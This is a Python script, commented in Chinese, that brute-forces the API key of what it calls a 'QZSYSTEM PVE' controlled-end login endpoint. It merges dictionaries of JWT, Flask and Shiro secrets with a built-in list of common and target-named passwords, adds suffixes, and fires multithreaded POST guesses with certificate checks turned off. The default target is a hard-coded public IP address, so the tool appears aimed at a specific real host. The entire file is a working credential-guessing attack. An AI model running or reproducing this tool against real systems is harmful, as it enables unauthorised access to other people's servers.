#!/usr/bin/env python3
# QZSYSTEM PVE 受控端 apikey 爆破
# python qz_apikey_brute.py
# python scripts/apikey-brute.py --target http://HOST:8000 --threads 64
# 字典默认取资源库：~/.dsh/aboutsecurity-resources/Dic（可用 DSH_RESOURCES_DIR 覆盖）
#   auth/jwt/jwt-secret.txt · auth/flask/flask-secret-key.txt · regular/keyword/keyword-common.txt
#   --with-shiro 追加 web/middleware/shiro/key.txt（101148 行，慢）
import argparse, sys, os, time, threading, queue, warnings
warnings.filterwarnings("ignore")
try:
    import requests
except ImportError:
    sys.exit("pip install requests")
requests.packages.urllib3.disable_warnings()

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36"

RES_ROOT = os.environ.get("DSH_RESOURCES_DIR") or os.path.join(os.path.expanduser("~"), ".dsh", "aboutsecurity-resources")
RES_DICTS = [
    "Dic/auth/jwt/jwt-secret.txt",
    "Dic/auth/flask/flask-secret-key.txt",
    "Dic/regular/keyword/keyword-common.txt",
]
RES_DICTS_BIG = ["Dic/web/middleware/shiro/key.txt"]

BUILTIN = """
admin administrator root toor test guest user demo
123456 12345678 1234567890 123456789 12345 1234 111111 000000 888888 666666 123123
abc123 qwerty qwerty123 password passwd p@ssw0rd admin123 admin888 root123
qzsystem qzsystem.com qzsystem123 qzsystem2019 qzsystem2023 qzsystem@2023 qzsystem@123
QZSYSTEM Qzsystem QZ@2023 qz123456 qz123 qz2023
phoring phoring.top phoring123 monitor monitor123
pve pve123 pve@123 proxmox proxmox123 proxmox@123
api apikey key secret token license auth
ikuai hass hassio nas nas123 homeassistant
hvh cs2 cs2bt arena forum 7iportal 7iapi ossapi cut cloud antiads hitokoto
home wxhvh zj speedtest
vhost host server node node1 master slave
china qq123456 a123456 aa123456 iloveyou
qwe123 asd123 zxcvbnm 1qaz2wsx 1q2w3e4r Passw0rd
""".split()


def load_res(paths, cap=0):
    out = []
    for rel in paths:
        p = os.path.join(RES_ROOT, rel.replace("/", os.sep))
        if not os.path.isfile(p):
            print(f"[!] 资源库缺字典 {rel}（先跑 npm run resources:sync）")
            continue
        with open(p, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                s = line.strip()
                if s:
                    out.append(s)
                    if cap and len(out) >= cap:
                        print(f"[*] 资源库字典命中上限 {cap}，写文件继续用 -w 指定更全的")
                        return out
        print(f"[+] 载入资源库字典 {rel}（{len(out)} 行累计）")
    return out


def gen_dict(extra=None, with_shiro=False, cap=0):
    keys = list(load_res(RES_DICTS, cap=0))
    if with_shiro:
        keys += load_res(RES_DICTS_BIG, cap=cap or 0)
    keys += [k for k in BUILTIN if k not in keys]
    if extra and os.path.isfile(extra):
        with open(extra, "r", encoding="utf-8", errors="ignore") as f:
            keys += [l.strip() for l in f if l.strip()]
    base = list(keys)
    for k in base:
        for suf in ("123", "2023", "2024", "@123", "!", "888"):
            keys.append(k + suf)
    return list(dict.fromkeys(keys))


class Bruter:
    def __init__(self, target, threads, delay, outfile):
        self.url = target.rstrip("/") + "/api/v1/login"
        self.threads, self.delay, self.outfile = threads, delay, outfile
        self.q = queue.Queue()
        self.hit = None
        self.lock = threading.Lock()
        self.count = 0
        self.start = time.time()
        self.stop = False

    def worker(self):
        s = requests.Session()
        s.headers.update({"User-Agent": UA, "Accept": "*/*"})
        while not self.stop:
            try:
                key = self.q.get_nowait()
            except queue.Empty:
                return
            try:
                r = s.post(self.url, data={"apikey": key}, timeout=8, verify=False)
                body = r.text
                with self.lock:
                    self.count += 1
                    if r.status_code == 200 and '"code":200' in body:
                        self.hit = (key, body[:300])
                        print(f"\n[+] HIT apikey = {key!r}\n    {body[:300]}")
                        with open(self.outfile, "a", encoding="utf-8") as f:
                            f.write(f"{key}\t{body.strip()}\n")
                        self.stop = True
                    elif r.status_code not in (200, 401):
                        print(f"[?] {key!r} HTTP {r.status_code} {body[:120]}")
                if self.delay:
                    time.sleep(self.delay)
            except Exception:
                pass
            finally:
                self.q.task_done()
                if self.count and self.count % 200 == 0:
                    el = time.time() - self.start
                    print(f"[*] {self.count} tried, {self.count/el:.0f}/s")

    def run(self, keys):
        for k in keys:
            self.q.put(k)
        ts = [threading.Thread(target=self.worker, daemon=True) for _ in range(self.threads)]
        [t.start() for t in ts]
        [t.join() for t in ts]
        el = time.time() - self.start
        print(f"\n[*] done {self.count} keys / {el:.1f}s")
        print("[*] hit" if self.hit else "[*] no hit")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://218.58.172.9:8000")
    ap.add_argument("--dict", default=None, help="额外字典文件（叠加在资源库字典之上）")
    ap.add_argument("--with-shiro", action="store_true", help="追加 shiro key.txt（101148 行）")
    ap.add_argument("--max", type=int, default=0, help="总 key 上限（0=不限）")
    ap.add_argument("--threads", type=int, default=32)
    ap.add_argument("--delay", type=float, default=0.0)
    ap.add_argument("--out", default="out/phoring/apikey_hit.txt")
    a = ap.parse_args()
    keys = gen_dict(a.dict, with_shiro=a.with_shiro, cap=a.max)
    print(f"[*] target {a.target}")
    print(f"[*] dict {len(keys)} keys（资源库 + 内置）/ {a.threads} threads")
    if not keys:
        sys.exit("[X] 没有可用字典：先 node scripts/sync-resources.mjs")
    os.makedirs(os.path.dirname(a.out) or ".", exist_ok=True)
    Bruter(a.target, a.threads, a.delay, a.out).run(keys)


if __name__ == "__main__":
    main()
